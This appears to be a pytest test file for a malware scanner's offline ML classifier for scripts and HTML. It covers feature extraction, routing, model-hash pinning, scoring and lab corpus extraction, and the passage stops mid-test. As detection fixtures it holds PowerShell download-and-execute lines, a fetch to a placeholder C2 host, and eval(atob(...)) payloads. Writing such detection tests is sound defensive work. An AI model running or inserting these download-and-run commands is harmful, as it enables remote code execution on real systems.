"""Unit & integration tests for Offline Script & HTML ML (Spec 024 Rev. 2)."""

from __future__ import annotations

import hashlib
import io
import json
import math
import time
import zipfile
from pathlib import Path
from typing import Any

import numpy as np
import pytest
from numpy.lib import format as np_format

from malaz import __main__ as cli
from malaz import config
from malaz.core.scoring import compute_score
from malaz.core.script_ml import (
    SCRIPT_ML_SCHEMA_VERSION,
    ScriptMlModelError,
    ScriptMlOutcome,
    clear_script_ml_cache,
    load_script_ml_model,
    score_script_bytes,
)
from malaz.core.script_ml_features import (
    SCRIPT_ML_FEATURE_DIM,
    SCRIPT_ML_HEAD_BYTES,
    SCRIPT_ML_TAIL_BYTES,
    SCRIPT_ML_TYPES,
    extract_script_ml_features,
    resolve_script_ml_route,
)
from malaz.i18n import (
    localized_incomplete_reason,
    localized_indicator_detail,
    localized_indicator_title,
)
from malaz.lab.script_ml_extract import (
    AIRGAP_NPZ_REQUIRED_MEMBERS,
    extract_script_features_corpus,
)
from malaz.models import (
    _INCOMPLETE_RULES,
    CAT_CONTENT,
    AnalysisContext,
    Indicator,
    RiskLevel,
    Severity,
)
from malaz.pipelines.generic_pipeline import GenericPipeline
from malaz.pipelines.script_ml_stage import run_script_ml_stage
from malaz.pipelines.web_pipeline import WebContentPipeline


def _make_synthetic_script_model(
    rules_root: Path,
    *,
    leaf_margin: float = 0.0,
    t_med: float = 0.4,
    t_high: float = 0.8,
    split_feature: int | None = None,
    split_threshold: float = 0.5,
    left_margin: float = -4.0,
    right_margin: float = 4.0,
) -> tuple[Path, str]:
    """Build a valid minimal Pure-NumPy GBDT .npz under ``rules_root/models/``."""
    models_dir = rules_root / "models"
    models_dir.mkdir(parents=True, exist_ok=True)
    model_path = models_dir / "script_ml_v1.npz"

    if split_feature is None:
        left_child = np.array([-1], dtype=np.int32)
        right_child = np.array([-1], dtype=np.int32)
        sf = np.array([0], dtype=np.uint16)
        thr = np.array([0.0], dtype=np.float64)
        lv = np.array([leaf_margin], dtype=np.float64)
        dl = np.array([0], dtype=np.uint8)
        max_depth = 0
    else:
        left_child = np.array([1, -1, -1], dtype=np.int32)
        right_child = np.array([2, -1, -1], dtype=np.int32)
        sf = np.array([split_feature, 0, 0], dtype=np.uint16)
        thr = np.array([split_threshold, 0.0, 0.0], dtype=np.float64)
        lv = np.array([0.0, left_margin, right_margin], dtype=np.float64)
        dl = np.array([1, 0, 0], dtype=np.uint8)
        max_depth = 1

    meta = {
        "schema_version": SCRIPT_ML_SCHEMA_VERSION,
        "feature_dim": SCRIPT_ML_FEATURE_DIM,
        "n_trees": 1,
        "total_nodes": int(left_child.shape[0]),
        "max_depth": max_depth,
        "model_version": "script_ml_v1_test",
    }
    meta_bytes = np.frombuffer(json.dumps(meta).encode("utf-8"), dtype=np.uint8)
    np.savez_compressed(
        model_path,
        left_child=left_child,
        right_child=right_child,
        split_feature=sf,
        threshold=thr,
        leaf_value=lv,
        default_left=dl,
        tree_offsets=np.array([0], dtype=np.int32),
        base_score=np.array([0.0], dtype=np.float64),
        thresholds=np.array([t_med, t_high], dtype=np.float64),
        meta_json=meta_bytes,
    )
    sha = hashlib.sha256(model_path.read_bytes()).hexdigest()
    return model_path, sha


# --------------------------------------------------------------------------- #
# 1. Feature Extractor Invariants (Paket A)
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize("kind", SCRIPT_ML_TYPES)
def test_feature_extractor_160_dim_finite_all_7_types(kind: str) -> None:
    sample = b"function hello() { return 42; }\n"
    vec, skip = extract_script_ml_features(sample, file_type=kind)
    assert skip is None
    assert vec is not None
    assert vec.shape == (160,)
    assert vec.dtype == np.float32
    assert bool(np.all(np.isfinite(vec)))
    # Block 1 one-hot check
    expected_idx = SCRIPT_ML_TYPES.index(kind)
    assert float(vec[expected_idx]) == 1.0
    assert float(np.sum(vec[:7])) == 1.0


def test_feature_extractor_rejects_unknown_type() -> None:
    with pytest.raises(ValueError, match="Unsupported script_ml file_type"):
        extract_script_ml_features(b"abc", file_type="other")


def test_feature_extractor_utf16le_without_bom() -> None:
    ascii_ps1 = "Invoke-WebRequest https://example.com/a.ps1; Start-Process calc.exe\n"
    utf16_no_bom = ascii_ps1.encode("utf-16-le")
    assert not utf16_no_bom.startswith((b"\xff\xfe", b"\xfe\xff"))

    vec_u16, skip_u16 = extract_script_ml_features(utf16_no_bom, file_type="ps1")
    vec_asc, skip_asc = extract_script_ml_features(ascii_ps1.encode("utf-8"), file_type="ps1")
    assert skip_u16 is None and vec_u16 is not None
    assert skip_asc is None and vec_asc is not None
    # Block 2[11] is_utf16 flag
    assert float(vec_u16[11]) == 1.0
    assert float(vec_asc[11]) == 0.0
    # Block 4 API clusters (Invoke-WebRequest & Start-Process) must match!
    assert np.allclose(vec_u16[44:68], vec_asc[44:68], atol=1e-6)


def test_feature_extractor_head_tail_window_catches_appended_payload() -> None:
    padding = b"// benign comment line\n" * 20_000  # ~460 KiB (> 320 KiB window)
    assert len(padding) > SCRIPT_ML_HEAD_BYTES + SCRIPT_ML_TAIL_BYTES
    tail_payload = b"\neval(atob('YWxlcnQoMSk='));\n"
    vec_clean, _ = extract_script_ml_features(padding, file_type="js")
    vec_tail, _ = extract_script_ml_features(padding + tail_payload, file_type="js")
    assert vec_clean is not None and vec_tail is not None
    # eval( is Block 4 cluster 0 (index 44), atob is cluster 15 (index 59)
    assert float(vec_clean[44]) == 0.0
    assert float(vec_tail[44]) > 0.0
    assert float(vec_tail[59]) > 0.0


def test_feature_extractor_4mib_adversarial_dos_under_budget() -> None:
    # 4 MiB adversarial single-line JS/HTML mix with repeated punctuation and escapes
    chunk = b"var a='\\x41<form><script>eval(1)</script>'+\"1.2.3.4\";"
    payload = (chunk * ((4 * 1024 * 1024) // len(chunk) + 1))[: 4 * 1024 * 1024]
    assert len(payload) == 4 * 1024 * 1024

    t0 = time.monotonic()
    vec, skip = extract_script_ml_features(
        payload,
        file_type="js",
        max_bytes=config.SCRIPT_ML_INPUT_MAX_BYTES,
        deadline=t0 + 1.5,
    )
    elapsed = time.monotonic() - t0
    assert skip is None
    assert vec is not None
    assert vec.shape == (160,)
    assert bool(np.all(np.isfinite(vec)))
    assert elapsed < 1.5, f"4 MiB adversarial extraction took {elapsed:.3f}s (>= 1.5s)"

    # 4 MiB + 1 must be skipped oversize
    vec_over, skip_over = extract_script_ml_features(
        payload + b"x",
        file_type="js",
        max_bytes=config.SCRIPT_ML_INPUT_MAX_BYTES,
    )
    assert vec_over is None
    assert skip_over is not None and skip_over.code == "oversize"


def test_feature_extractor_expired_deadline_returns_skip() -> None:
    vec, skip = extract_script_ml_features(
        b"console.log('hi');",
        file_type="js",
        deadline=time.monotonic() - 0.1,
    )
    assert vec is None
    assert skip is not None and skip.code == "deadline"


def test_script_ml_url_masking_invariant() -> None:
    """Mutation #72 target: Block 5 hashes must be invariant to URLs, IPs, and Base64 blobs."""
    b64_a = "QW5vdGhlclJhbmRvbUJhc2U2NEJsb2IxMjM0NTY3ODkwMTIzNDU2Nzg5MA=="
    b64_b = "Wlp6enp6enp6enp6enp6enp6enp6enp6OTg3NjU0MzIxMDk4NzY1NDMyMTA="
    s1 = (
        f"var MyVeryLongCamelCaseComponentFactoryProviderName = 1;\n"
        f"fetch('https://c2-alpha-111.example.invalid/gate/drop.php?id=1');\n"
        f"var host = '198.51.100.42';\n"
        f"var blob = '{b64_a}';\n"
    ).encode()
    s2 = (
        f"var MyVeryLongCamelCaseComponentFactoryProviderName = 1;\n"
        f"fetch('https://c2-omega-999.other-domain.invalid/panel/bin.exe?x=9');\n"
        f"var host = '203.0.113.77';\n"
        f"var blob = '{b64_b}';\n"
    ).encode()

    v1, _ = extract_script_ml_features(s1, file_type="js")
    v2, _ = extract_script_ml_features(s2, file_type="js")
    assert v1 is not None and v2 is not None
    # Block 5 [68:160] (60 token bins + 32 structural bigram bins) MUST be bit-identical!
    assert np.allclose(v1[68:160], v2[68:160], atol=1e-6), (
        "URL/IP/Blob masking failed: Block 5 changed across different C2 URLs/IPs/blobs"
    )
    # Normal CamelCase JS identifier must NOT be masked as a blob (changing it changes Block 5)
    s3 = s1.replace(
        b"MyVeryLongCamelCaseComponentFactoryProviderName",
        b"CompletelyDifferentBenignRendererModuleHandlerName",
    )
    v3, _ = extract_script_ml_features(s3, file_type="js")
    assert v3 is not None
    assert not np.allclose(v1[68:128], v3[68:128], atol=1e-6)


def test_hta_runs_both_js_and_vbs_deobfuscation() -> None:
    hta_vbs = (
        b"<html><head><hta:application id='x'></head>"
        b"<script language='VBScript'>"
        b'Dim s: s = Chr(119) & Chr(115) & Chr(99) & Chr(114) & Chr(105) & Chr(112) & Chr(116) & ".shell"'
        b"</script>"
        b"<script language='JScript'>"
        b"var x = String.fromCharCode(101,118,97,108);"
        b"</script></html>"
    )
    vec, skip = extract_script_ml_features(hta_vbs, file_type="hta")
    assert skip is None and vec is not None
    # Block 3: deobf_changed == 1.0, techniques >= 2 (JS + VBS)
    assert float(vec[32]) == 1.0
    assert float(vec[33]) >= math.log1p(2) - 1e-5
    # Block 4 cluster 1 (wscript.shell) revealed by VBS Chr decoding!
    assert float(vec[45]) > 0.0


def test_block4_no_double_counting_and_no_mailto() -> None:
    html_mailto = (
        b"<html><body><a href='mailto:support@example.com'>Contact</a>"
        b"<script>fetch('/api/v1/items');</script></body></html>"
    )
    vec, skip = extract_script_ml_features(html_mailto, file_type="html")
    assert skip is None and vec is not None
    # Block 4 cluster 10 (fetch() == 1 -> log1p(1), NOT log1p(2))
    assert math.isclose(float(vec[44 + 10]), math.log1p(1), rel_tol=1e-5)
    # Block 4 cluster 23 (no mailto:!) must be 0.0
    assert float(vec[44 + 23]) == 0.0


# --------------------------------------------------------------------------- #
# 2. Disjoint Routing & Top-Level depth=0 Enforcement (Paket A + C)
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    ("det", "suf", "is_svg", "expected"),
    [
        ("js", ".js", False, ("generic", "js")),
        ("text", ".mjs", False, ("generic", "js")),
        ("text", ".cjs", False, ("generic", "js")),
        ("ps1", ".ps1", False, ("generic", "ps1")),
        ("text", ".psm1", False, ("generic", "ps1")),
        ("text", ".psd1", False, ("generic", "ps1")),
        ("vbs", ".vbs", False, ("generic", "vbs")),
        ("text", ".vbe", False, ("generic", "vbs")),
        ("batch", ".bat", False, ("generic", "batch")),
        ("text", ".cmd", False, ("generic", "batch")),
        ("html", ".hta", False, ("web", "hta")),
        ("text", ".hta", False, ("web", "hta")),
        ("html", ".html", False, ("web", "html")),
        ("html", ".htm", False, ("web", "html")),
        ("text", ".shtml", False, ("web", "html")),
        ("xml", ".xhtml", False, ("web", "html")),
        ("text", ".xht", False, ("web", "html")),
        ("text", ".mht", False, ("web", "html")),
        ("text", ".mhtml", False, ("web", "html")),
        ("xml", ".svg", True, ("web", "svg")),
        ("xml", ".xml", True, ("web", "svg")),
        # Polyglot poly.js with HTML magic -> Web priority ONLY (never Generic!)
        ("html", ".js", False, ("web", "html")),
        # Plain XML (e.g. rechnung.xml) -> NEVER scanned
        ("xml", ".xml", False, (None, None)),
        # Magic-only extensionless script
        ("ps1", "", False, ("generic", "ps1")),
        ("js", "", False, ("generic", "js")),
        # Non-script binary
        ("pe", ".exe", False, (None, None)),
        ("pdf", ".pdf", False, (None, None)),
    ],
)
def test_resolve_script_ml_route_matrix(
    det: str,
    suf: str,
    is_svg: bool,
    expected: tuple[str | None, str | None],
) -> None:
    assert resolve_script_ml_route(det, suf, is_svg=is_svg) == expected


def test_polyglot_js_and_iframe_srcdoc_disjoint_single_invocation(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls: list[tuple[str, str]] = []

    def _fake_score(
        data: bytes,
        *,
        file_type: str,
        deadline: float | None = None,
        **_kwargs: Any,
    ) -> ScriptMlOutcome:
        calls.append((file_type, str(len(data))))
        return ScriptMlOutcome(
            status="ok",
            probability=0.05,
            band="clean",
            skip_reason=None,
            model_version="test",
            threshold=0.5,
        )

    monkeypatch.setattr("malaz.pipelines.script_ml_stage.score_script_bytes", _fake_score)

    # 1. Polyglot poly.js detected as HTML: Generic skips, Web runs ONCE
    poly_data = (
        b"<html><body><iframe srcdoc='<script>var a=1;</script>'></iframe></body></html>"
    )
    ctx_poly = AnalysisContext(
        path=Path("poly.js"),
        data=poly_data,
        size=len(poly_data),
        detected_type="html",
    )
    GenericPipeline().analyze(ctx_poly)
    assert calls == [], "GenericPipeline must NOT invoke Script-ML on HTML polyglot poly.js"
    WebContentPipeline().analyze(ctx_poly)
    assert len(calls) == 1 and calls[0][0] == "html", (
        f"WebContentPipeline must invoke Script-ML exactly ONCE (depth=0 only), got {calls}"
    )

    # 2. Plain XML rechnung.xml: neither pipeline invokes Script-ML
    calls.clear()
    xml_data = b'<?xml version="1.0"?><Invoice><Total>100</Total></Invoice>'
    ctx_xml = AnalysisContext(
        path=Path("rechnung.xml"),
        data=xml_data,
        size=len(xml_data),
        detected_type="xml",
    )
    GenericPipeline().analyze(ctx_xml)
    WebContentPipeline().analyze(ctx_xml)
    assert calls == []


# --------------------------------------------------------------------------- #
# 3. Model Integrity, Completeness & Scoring Truth Table (Paket B + C + E)
# --------------------------------------------------------------------------- #


def test_script_ml_tampered_sha256_returns_unavailable(tmp_path: Path) -> None:
    """Mutation #69 target: tampered or empty SHA-256 pin must fail closed."""
    model_path, valid_sha = _make_synthetic_script_model(tmp_path, leaf_margin=2.0)

    # Valid pin loads cleanly
    loaded = load_script_ml_model(
        model_path, expected_sha256=valid_sha, rules_root=tmp_path
    )
    assert loaded.feature_dim == 160

    # Tampered pin raises ScriptMlModelError
    bad_sha = ("0" if valid_sha[0] != "0" else "1") + valid_sha[1:]
    with pytest.raises(ScriptMlModelError):
        load_script_ml_model(model_path, expected_sha256=bad_sha, rules_root=tmp_path)

    # Empty pin fails closed (never skips verification)
    with pytest.raises(ScriptMlModelError):
        load_script_ml_model(model_path, expected_sha256="", rules_root=tmp_path)

    # score_script_bytes maps tampered pin to status="unavailable"
    clear_script_ml_cache()
    outcome = score_script_bytes(
        b"console.log(1);",
        file_type="js",
        model_path=model_path,
        expected_sha256=bad_sha,
        rules_root=tmp_path,
    )
    assert outcome.status == "unavailable"


def test_script_ml_incomplete_rules_registered() -> None:
    """Mutation #71 target: completeness registration & DE/EN/TR i18n parity."""
    assert "SCRIPT_ML_SKIPPED" in _INCOMPLETE_RULES
    assert "SCRIPT_ML_UNAVAILABLE" in _INCOMPLETE_RULES
    assert "SCRIPT_ML_UNAVAILABLE" in config.ENGINE_STATUS_RULE_IDS
    assert "SCRIPT_ML_SKIPPED" not in config.ENGINE_STATUS_RULE_IDS

    for rid in (
        "SCRIPT_ML_HIGH",
        "SCRIPT_ML_SUSPICIOUS",
        "SCRIPT_ML_SKIPPED",
        "SCRIPT_ML_UNAVAILABLE",
    ):
        probe_ind = Indicator(rid, "fallback", "fallback", Severity.INFO, CAT_CONTENT, weight=0)
        for lang in ("en", "tr"):
            title = localized_indicator_title(probe_ind, lang=lang)
            detail = localized_indicator_detail(probe_ind, lang=lang)
            assert title != "fallback" and title.strip()
            assert detail != "fallback" and detail.strip()

    for de_reason in (
        "Offline-Skript-ML übersprungen",
        "Offline-Skript-ML nicht verfügbar",
    ):
        for lang in ("en", "tr"):
            loc = localized_incomplete_reason(de_reason, lang=lang)
            assert loc != de_reason and loc.strip()


def test_script_ml_stage_completeness_boundaries(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # 0-byte file -> clean [], NOT incomplete!
    ctx_zero = AnalysisContext(path=Path("empty.js"), data=b"", size=0, detected_type="js")
    assert run_script_ml_stage(ctx_zero, script_type="js", source="generic") == []

    # Truncated file -> SCRIPT_ML_SKIPPED
    ctx_trunc = AnalysisContext(
        path=Path("big.js"), data=b"var a=1;", size=999_999, detected_type="js"
    )
    inds_trunc = run_script_ml_stage(ctx_trunc, script_type="js", source="generic")
    assert [i.rule_id for i in inds_trunc] == ["SCRIPT_ML_SKIPPED"]
    assert inds_trunc[0].weight == 0 and inds_trunc[0].severity == Severity.INFO

    # Oversize (> 4 MiB) -> SCRIPT_ML_SKIPPED
    over_sz = config.SCRIPT_ML_INPUT_MAX_BYTES + 1
    ctx_over = AnalysisContext(
        path=Path("huge.js"), data=b"a" * 16, size=over_sz, detected_type="js"
    )
    inds_over = run_script_ml_stage(ctx_over, script_type="js", source="generic")
    assert [i.rule_id for i in inds_over] == ["SCRIPT_ML_SKIPPED"]

    # Expired deadline -> SCRIPT_ML_SKIPPED
    ctx_dl = AnalysisContext(
        path=Path("slow.js"),
        data=b"var a=1;",
        size=8,
        detected_type="js",
        deadline=time.monotonic() - 1.0,
    )
    inds_dl = run_script_ml_stage(ctx_dl, script_type="js", source="generic")
    assert [i.rule_id for i in inds_dl] == ["SCRIPT_ML_SKIPPED"]

    # Unexpected exception -> fail-closed SCRIPT_ML_UNAVAILABLE
    def _boom(*_a: Any, **_kw: Any) -> ScriptMlOutcome:
        raise RuntimeError("corrupt runtime state")

    monkeypatch.setattr("malaz.pipelines.script_ml_stage.score_script_bytes", _boom)
    ctx_ok = AnalysisContext(path=Path("x.js"), data=b"var a=1;", size=8, detected_type="js")
    inds_err = run_script_ml_stage(ctx_ok, script_type="js", source="generic")
    assert [i.rule_id for i in inds_err] == ["SCRIPT_ML_UNAVAILABLE"]
    assert inds_err[0].weight == 0


def test_script_ml_scoring_truth_table(monkeypatch: pytest.MonkeyPatch) -> None:
    """Mutation #70 target: verify exact Spec 024 scoring truth table incl. AV_CLEAN clamp."""
    ctx = AnalysisContext(path=Path("test.js"), data=b"var a=1;", size=8, detected_type="js")

    def _emit(band: str, prob: float, thr: float) -> list[Indicator]:
        monkeypatch.setattr(
            "malaz.pipelines.script_ml_stage.score_script_bytes",
            lambda *_a, **_kw: ScriptMlOutcome(
                status="ok",
                probability=prob,
                band=band,  # type: ignore[arg-type]
                skip_reason=None,
                model_version="script_ml_v1",
                threshold=thr,
            ),
        )
        return run_script_ml_stage(ctx, script_type="js", source="generic")

    av_clean_2 = [
        Indicator("AV_CLEAN", "Defender clean", "", Severity.INFO, CAT_CONTENT, weight=0),
        Indicator("CLAMAV_CLEAN", "ClamAV clean", "", Severity.INFO, CAT_CONTENT, weight=0),
    ]

    # 1. SCRIPT_ML_HIGH alone: weight 25 -> YELLOW (25 static, clamped to 20 with 2x AV_CLEAN)
    high_inds = _emit("high", 0.99, 0.95)
    assert len(high_inds) == 1
    assert high_inds[0].rule_id == "SCRIPT_ML_HIGH"
    assert high_inds[0].severity == Severity.MEDIUM
    assert high_inds[0].weight == 25
    assert high_inds[0].category == CAT_CONTENT

    sb_high_static = compute_score(high_inds)
    assert sb_high_static.score == 25 and sb_high_static.risk_level == RiskLevel.YELLOW
    sb_high_av = compute_score(high_inds + av_clean_2)
    assert sb_high_av.score == 20 and sb_high_av.risk_level == RiskLevel.YELLOW

    # 2. SCRIPT_ML_HIGH (25) + JS_OBFUSCATOR_STRUCTURE (25) -> RED (50) static, YELLOW (42) w/ AV
    obf = Indicator("JS_OBFUSCATOR_STRUCTURE", "Obf", "", Severity.MEDIUM, CAT_CONTENT, weight=25)
    assert compute_score([*high_inds, obf]).risk_level == RiskLevel.RED
    assert compute_score([*high_inds, obf, *av_clean_2]).score == 42

    # 3. SCRIPT_ML_HIGH (25) + HTML_HTA_EXECUTABLE (35) -> RED (60 static, 52 w/ 2x AV_CLEAN)
    hta = Indicator("HTML_HTA_EXECUTABLE", "HTA", "", Severity.HIGH, CAT_CONTENT, weight=35)
    assert compute_score([*high_inds, hta]).risk_level == RiskLevel.RED
    assert compute_score([*high_inds, hta, *av_clean_2]).risk_level == RiskLevel.RED

    # 4. SCRIPT_ML_SUSPICIOUS alone: weight 15 -> GREEN (15 static, 7 w/ 2x AV_CLEAN)
    med_inds = _emit("medium", 0.85, 0.80)
    assert len(med_inds) == 1
    assert med_inds[0].rule_id == "SCRIPT_ML_SUSPICIOUS"
    assert med_inds[0].severity == Severity.LOW
    assert med_inds[0].weight == 15
    assert compute_score(med_inds).risk_level == RiskLevel.GREEN
    assert compute_score(med_inds + av_clean_2).risk_level == RiskLevel.GREEN

    # 5. SCRIPT_ML_SUSPICIOUS (15) + GEN_SCRIPT_DEOBFUSCATED (15) -> YELLOW (30 / 22)
    deobf15 = Indicator("GEN_SCRIPT_DEOBFUSCATED", "Deobf", "", Severity.LOW, CAT_CONTENT, weight=15)
    assert compute_score([*med_inds, deobf15]).risk_level == RiskLevel.YELLOW
    assert compute_score([*med_inds, deobf15, *av_clean_2]).risk_level == RiskLevel.YELLOW

    # 6. Clean band -> []
    assert _emit("clean", 0.10, 0.80) == []


# --------------------------------------------------------------------------- #
# 4. Air-Gap Lab Extraction CLI & Schema Validator (Paket D)
# --------------------------------------------------------------------------- #


def test_extract_script_features_cli_requires_lab_mode_and_disallows_conflicts(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    corpus_dir = tmp_path / "corpus"
    corpus_dir.mkdir()
    manifest_p = tmp_path / "manifest.json"
    manifest_p.write_text('{"files": []}', encoding="utf-8")
    out_npz = tmp_path / "out.npz"

    # Without MALAZ_LAB_MODE=1 -> fail-closed Exit 2
    monkeypatch.delenv("MALAZ_LAB_MODE", raising=False)
    rc = cli.main(
        [
            "--extract-script-features",
            str(corpus_dir),
            "--manifest",
            str(manifest_p),
            "--out",
            str(out_npz),
        ]
    )
    assert rc == 2
    assert not out_npz.exists()

    # Combined with --cli under MALAZ_LAB_MODE=1 -> Exit 2 (SystemExit from parser.error)
    monkeypatch.setenv("MALAZ_LAB_MODE", "1")
    with pytest.raises(SystemExit) as exc_info:
        cli.main(
            [
                "--extract-script-features",
                str(corpus_dir),
                "--manifest",
                str(manifest_p),
                "--out",
                str(out_npz),
                "--cli",
                str(manifest_p),
            ]
        )
    assert exc_info.value.code == 2

    # Combined with --lang under MALAZ_LAB_MODE=1 -> Exit 2 (not silently ignored)
    with pytest.raises(SystemExit) as exc_lang:
        cli.main(
            [
                "--extract-script-features",
                str(corpus_dir),
                "--manifest",
                str(manifest_p),
                "--out",
                str(out_npz),
                "--lang",
                "en",
            ]
        )
    assert exc_lang.value.code == 2

    # Empty-string value option (--csv "") must also be rejected, not silently ignored
    with pytest.raises(SystemExit) as exc_csv_empty:
        cli.main(
            [
                "--extract-script-features",
                str(corpus_dir),
                "--manifest",
                str(manifest_p),
                "--out",
                str(out_npz),
                "--csv",
                "",
            ]
        )
    assert exc_csv_empty.value.code == 2


def test_extract_script_features_strict_5member_schema_and_clustering(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    corpus_dir = tmp_path / "corpus"
    corpus_dir.mkdir()

    # Two near-duplicate unknown-family JS samples + one known-family PS1 +
    # one test-split sample (must be EXCLUDED!) + one benign sample (EXCLUDED!) + one PE (EXCLUDED!)
    js_dup_1 = b"eval(atob('YWxlcnQoMSk=')); fetch('https://a.example.invalid/x'); var x=1;\n"
    js_dup_2 = b"eval(atob('YWxlcnQoMSk=')); fetch('https://b.example.invalid/y'); var y=2;\n"
    ps1_known = b"Invoke-WebRequest https://c.example.invalid/p.exe; Start-Process p.exe\n"
    js_test = b"eval(atob('dGVzdA=='));\n"
    js_benign = b"console.log('benign');\n"
    non_script = b"%PDF-1.7\n1 0 obj<<>>endobj\n"

    files_spec = [
        ("m1.js", js_dup_1, "js", "unknown", "malicious", "dev"),
        ("m2.js", js_dup_2, "js", "unknown", "malicious", "train"),
        ("m3.ps1", ps1_known, "ps1", "TestFamilyA", "malicious", "dev"),
        ("m_test.js", js_test, "js", "TestFamilyB", "malicious", "test"),
        ("b1.js", js_benign, "js", "benign", "benign", "dev"),
        ("doc.pdf", non_script, "pdf", "unknown", "malicious", "dev"),
    ]
    manifest_entries = []
    for fname, raw, ftype, fam, lbl, sp in files_spec:
        (corpus_dir / fname).write_bytes(raw)
        manifest_entries.append(
            {
                "name": fname,
                "sha256": hashlib.sha256(raw).hexdigest(),
                "type": ftype,
                "family": fam,
                "label": lbl,
                "split": sp,
                "source": "unit_test",
                "first_seen": "2026-12-17",
                "notes": "",
            }
        )
    manifest_p = tmp_path / "manifest.json"
    manifest_p.write_text(
        json.dumps({"schema_version": 1, "corpus": {"id": "t"}, "files": manifest_entries}),
        encoding="utf-8",
    )
    out_npz = tmp_path / "malicious_vectors.npz"

    monkeypatch.setenv("MALAZ_LAB_MODE", "1")
    rc = cli.main(
        [
            "--extract-script-features",
            str(corpus_dir),
            "--manifest",
            str(manifest_p),
            "--out",
            str(out_npz),
        ]
    )
    assert rc == 0
    assert out_npz.is_file()

    # Verify strict 5-member pickle-free comment-free numeric schema
    with zipfile.ZipFile(out_npz, "r") as zf:
        assert zf.comment == b""
        names = [info.filename for info in zf.infolist()]
        assert set(names) == AIRGAP_NPZ_REQUIRED_MEMBERS
        assert len(names) == 5
        for info in zf.infolist():
            assert info.comment == b""
        x_arr = np_format.read_array(io.BytesIO(zf.read("X.npy")), allow_pickle=False)
        y_arr = np_format.read_array(io.BytesIO(zf.read("y.npy")), allow_pickle=False)
        t_arr = np_format.read_array(io.BytesIO(zf.read("file_type_id.npy")), allow_pickle=False)
        g_arr = np_format.read_array(io.BytesIO(zf.read("cluster_group.npy")), allow_pickle=False)
        sv_arr = np_format.read_array(io.BytesIO(zf.read("schema_version.npy")), allow_pickle=False)

    assert x_arr.dtype == np.float32 and x_arr.shape == (3, 160)
    assert bool(np.all(np.isfinite(x_arr)))
    assert y_arr.dtype == np.uint8 and y_arr.tolist() == [1, 1, 1]
    assert t_arr.dtype == np.uint8 and t_arr.tolist() == [0, 0, 1]  # js, js, ps1
    assert g_arr.dtype == np.uint64 and g_arr.shape == (3,)
    # Near-duplicate unknown JS samples (indices 0 & 1) MUST share the same cluster_group ID!
    assert g_arr[0] == g_arr[1]
    assert g_arr[0] != g_arr[2]
    assert sv_arr.dtype == np.int32 and sv_arr.tolist() == [1]

    # Verify SHA-256 chain-of-custody mismatch fails closed
    (corpus_dir / "m1.js").write_bytes(b"tampered();")
    with pytest.raises(ValueError, match="SHA-256"):
        extract_script_features_corpus(corpus_dir, manifest_p, tmp_path / "fail.npz")


def test_feature_extractor_utf16_large_tail_preserved() -> None:
    """UTF-16LE/BE files > 320 KiB must keep tail payloads aligned and decodable."""
    pad_line = "# benign comment padding line for head window\n"
    tail_str = "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.7/x.ps1')"

    # 1. UTF-16LE with BOM (> 320 KiB)
    le_data = b"\xff\xfe" + (pad_line * 4500).encode("utf-16-le") + tail_str.encode("utf-16-le")
    assert len(le_data) > SCRIPT_ML_HEAD_BYTES + SCRIPT_ML_TAIL_BYTES
    vec_le, skip_le = extract_script_ml_features(le_data, file_type="ps1")
    assert skip_le is None and vec_le is not None
    assert vec_le[11] == pytest.approx(1.0)  # is_utf16
    assert vec_le[31] > 0.0  # URL + IP in tail
    assert vec_le[44 + 2] > 0.0  # Invoke-Expression in tail
    assert vec_le[44 + 6] > 0.0  # WebClient / DownloadString in tail

    # 2. BOM-less UTF-16BE (> 320 KiB, odd byte length with trailing byte)
    be_data = (pad_line * 4500).encode("utf-16-be") + tail_str.encode("utf-16-be") + b"\x00"
    assert len(be_data) > SCRIPT_ML_HEAD_BYTES + SCRIPT_ML_TAIL_BYTES
    vec_be, skip_be = extract_script_ml_features(be_data, file_type="ps1")
    assert skip_be is None and vec_be is not None
    assert vec_be[11] == pytest.approx(1.0)
    assert vec_be[31] > 0.0
    assert vec_be[44 + 2] > 0.0


def test_feature_extractor_benign_js_function_not_counted_as_eval() -> None:
    """Lowercase JS function() must NOT inflate Block 4 Cluster 0 (eval/Function)."""
    benign = b"function a() { return 1; }\nvar ys = [1, 2].map(function(n) { return n + 1; });\n"
    vec_ben, skip_ben = extract_script_ml_features(benign, file_type="js")
    assert skip_ben is None and vec_ben is not None
    assert vec_ben[44] == pytest.approx(0.0)

    for payload in (
        b"eval('1+1');",
        b"var f = new Function('return 1');",
        b"var f = Function('return 1');",
    ):
        vec_bad, skip_bad = extract_script_ml_features(payload, file_type="js")
        assert skip_bad is None and vec_bad is not None
        assert vec_bad[44] > 0.0


def test_feature_extractor_html_large_tail_script_deobfuscated() -> None:
    """HTML files between 256 KiB and 320 KiB must still parse & deobfuscate tail <script>."""
    filler = "<p>regular benign document paragraph</p>\n" * 7000  # ~280 KiB
    html = f"<html><body>{filler}<script>eval(atob('YWxlcnQoMSk='))</script></body></html>".encode()
    assert 256 * 1024 < len(html) < SCRIPT_ML_HEAD_BYTES + SCRIPT_ML_TAIL_BYTES
    vec, skip = extract_script_ml_features(html, file_type="html")
    assert skip is None and vec is not None
    assert vec[32] == pytest.approx(1.0)  # deobf_changed


def test_feature_extractor_large_deobf_tokens_preserved_in_block5() -> None:
    """On ~320 KiB scripts, deobfuscated tokens must NOT be sliced away before Block 5."""
    pad = "var x = 1;\n" * 30_000  # ~330 KiB (> 320 KiB window)
    # >=40-char Base64 strings with digit+alpha mix are masked to __blob__ in raw text,
    # so Block 5 can ONLY distinguish sample A vs B if deobf_text survives into hash_source!
    tok_a = "YWxwaGFfdW5pcXVlX2RlY29kZWRfcGF5bG9hZF9pZGVudGlmaWVyXzEyMzQ1"
    head_a = (f"var a = atob('{tok_a}');\n" + pad).encode()
    tok_b = "emV0YV9kaXN0aW5jdF9kZWNvZGVkX3BheWxvYWRfaWRlbnRpZmllcl82Nzg5MA=="
    head_b = (f"var a = atob('{tok_b}');\n" + pad).encode()
    assert len(head_a) > SCRIPT_ML_HEAD_BYTES + SCRIPT_ML_TAIL_BYTES
    vec_a, skip_a = extract_script_ml_features(head_a, file_type="js")
    vec_b, skip_b = extract_script_ml_features(head_b, file_type="js")
    assert skip_a is None and vec_a is not None
